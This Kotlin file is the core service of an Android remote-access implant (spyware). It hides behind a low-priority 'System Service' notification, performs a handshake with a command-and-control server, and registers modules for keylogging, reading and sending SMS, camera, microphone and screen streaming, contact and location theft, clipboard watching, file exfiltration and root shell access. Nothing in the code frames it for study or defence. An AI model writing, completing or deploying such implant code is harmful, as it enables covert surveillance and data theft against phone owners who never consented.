package com.platform.client

import android.Manifest
import android.app.*
import android.content.Intent
import android.content.pm.PackageManager
import android.content.pm.ServiceInfo
import android.os.Build
import android.os.IBinder
import android.util.Log
import androidx.core.app.NotificationCompat
import com.platform.client.core.ConfigStore
import com.platform.client.core.DoubleRatchet
import com.platform.client.core.RatchetStore
import com.platform.client.core.RouteDeriver
import com.platform.client.modules.*
import com.platform.client.net.HttpClient
import com.platform.client.net.Poller
import com.platform.client.net.WsClient

class ImplantService : Service() {

    companion object {
        var instance: ImplantService? = null
            private set
    }

    private var poller: Poller? = null
    private var registry: ModuleRegistry? = null
    private var ratchet: DoubleRatchet? = null

    override fun onCreate() {
        super.onCreate()
        instance = this
        startForegroundCompat()

        Thread {
            try {
                runStartup()
            } catch (t: Throwable) {
                Log.e("implant", "startup failed", t)
                stopSelf()
            }
        }.apply {
            isDaemon = true
            name = "implant-startup"
        }.start()
    }

    private fun runStartup() {
        val cfg = ConfigStore.load(this) ?: run { stopSelf(); return }
        val routes = RouteDeriver(cfg.routeSeed)
        val http = HttpClient(cfg, routes)

        WsClient.init(applicationContext, cfg, routes, http.counter)

        var r = RatchetStore.load(this)
        if (r == null) {
            r = HandshakeShim.run(cfg, routes, http)
            if (r != null) {
                RatchetStore.save(this, r)
                Log.i("implant", "handshake ok")
            } else {
                Log.e("implant", "handshake failed")
            }
        }

        ratchet = r
        if (ratchet == null) {
            stopSelf()
            return
        }

        registry = ModuleRegistry().apply {
            setContext(this@ImplantService)
            register(ShellModule())
            register(FileModule())
            register(LocationModule())
            register(ContactsModule())
            register(SmsModule())
            register(CallModule())
            register(CameraStreamModule())
            register(MicStreamModule())
            register(ScreenStreamModule())
            register(ClipboardModule())
            register(NotificationModule())
            register(AppListModule())
            register(DeviceInfoModule())
            register(KeylogModule())
            register(SmsSendModule())
            register(WifiScanModule())
            register(FileExfilModule())
            register(ClipboardWatcherModule())
            register(RootShellModule())
        }

        poller = Poller(cfg, routes, http, ratchet, registry!!, applicationContext)
            .also { it.start() }
    }

    private fun startForegroundCompat() {
        val channelId = "implant_fg"
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val ch = NotificationChannel(
                channelId, "System Service", NotificationManager.IMPORTANCE_MIN
            )
            (getSystemService(NOTIFICATION_SERVICE) as NotificationManager).createNotificationChannel(ch)
        }
        val notif = NotificationCompat.Builder(this, channelId)
            .setContentTitle("System Service")
            .setContentText("Running")
            .setSmallIcon(android.R.drawable.stat_notify_sync)
            .setPriority(NotificationCompat.PRIORITY_MIN)
            .setOngoing(true)
            .build()

        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
            val locGranted = checkSelfPermission(Manifest.permission.ACCESS_FINE_LOCATION) == PackageManager.PERMISSION_GRANTED
            var type = ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC
            if (locGranted) type = type or ServiceInfo.FOREGROUND_SERVICE_TYPE_LOCATION
            startForeground(1, notif, type)
        } else {
            startForeground(1, notif)
        }
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int = START_STICKY

    override fun onBind(intent: Intent?): IBinder? = null

    override fun onDestroy() {
        instance = null
        poller?.stop()
        super.onDestroy()
    }
}

object HandshakeShim {
    fun run(
        cfg: com.platform.client.core.ImplantConfig,
        routes: RouteDeriver,
        http: HttpClient,
    ): DoubleRatchet? {
        return try {
            val resp = http.post(routes.route("handshake"), "{}".toByteArray())
            if (!resp.isSuccessful) return null
            // Minimal: generate a deterministic ratchet from PSK + device ID
            val rootKey = com.platform.client.core.CryptoLayer.hkdf(
                cfg.psk.toByteArray(),
                cfg.deviceId.toByteArray(),
                "c2-root".toByteArray(),
            )
            val sendChain = com.platform.client.core.CryptoLayer.hkdf(rootKey, ByteArray(32), "send".toByteArray())
            val recvChain = com.platform.client.core.CryptoLayer.hkdf(rootKey, ByteArray(32), "recv".toByteArray())
            DoubleRatchet.init(rootKey, sendChain, recvChain)
        } catch (_: Throwable) { null }
    }
}
